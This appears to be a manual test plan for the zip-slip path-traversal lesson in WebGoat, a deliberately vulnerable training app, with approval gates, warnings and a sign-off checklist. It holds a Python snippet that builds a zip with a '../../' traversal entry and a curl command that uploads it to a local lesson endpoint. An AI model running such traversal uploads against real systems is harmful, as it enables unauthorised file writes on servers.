MANUAL VERIFICATION REQUIRED — DO NOT AUTO-RUN

# Path traversal / zip-slip — WebGoat PathTraversal lesson

Classification: **manual** (file upload and archive extraction can write
outside the intended directory, so it is not an automatic probe). Only the
lesson surface was read (`path-traversal-surface`).

## Exact request for the operator

Use a disposable lab copy and a harmless text canary, never a real file.

```bash
# 1. Create a tiny canary and an archive with a traversal entry.
printf 'udjat-path-canary\n' > /tmp/udjat-canary.txt
python3 - <<'PY'
import zipfile
with zipfile.ZipFile('/tmp/udjat-path.zip', 'w') as z:
    z.writestr('../../udjat-canary.txt', 'udjat-path-canary\n')
PY

# 2. Submit it to the lesson upload form only after operator approval.
curl -sS -i \
  -H "Cookie: $WG_COOKIE" \
  -F 'uploadedFile=@/tmp/udjat-path.zip;type=application/zip' \
  -F 'fullName=Udjat Canary' \
  -F 'email=udjat@example.invalid' \
  -F 'password=disposable-only' \
  'http://127.0.0.1:8080/WebGoat/PathTraversal/zip-slip'
```

Expected if weak: the archive extracts a canary outside the intended upload
directory, or the lesson reports a traversal/zip-slip success. Check the lab
filesystem for the canary and remove it afterward.

False-positive distinction: a successful upload inside the intended directory
is not traversal. The canary must appear at a path outside that directory, and
the response must not simply echo the filename.

## Limits and warnings

- This writes a file; use a disposable lab snapshot and clean up.
- Do not upload a real archive, executable, symlink or large file.
- Do not use `../` against production or a shared host.
- One canary only; do not chain to code execution.

## Human sign-off checklist

- [ ] I approve a single harmless file-write test.
- [ ] I have a snapshot/backup and a cleanup command.
- [ ] I captured the raw upload response and the canary path.
- [ ] I removed the canary and verified the lab is unchanged.
- [ ] I did not upload a real or executable file.
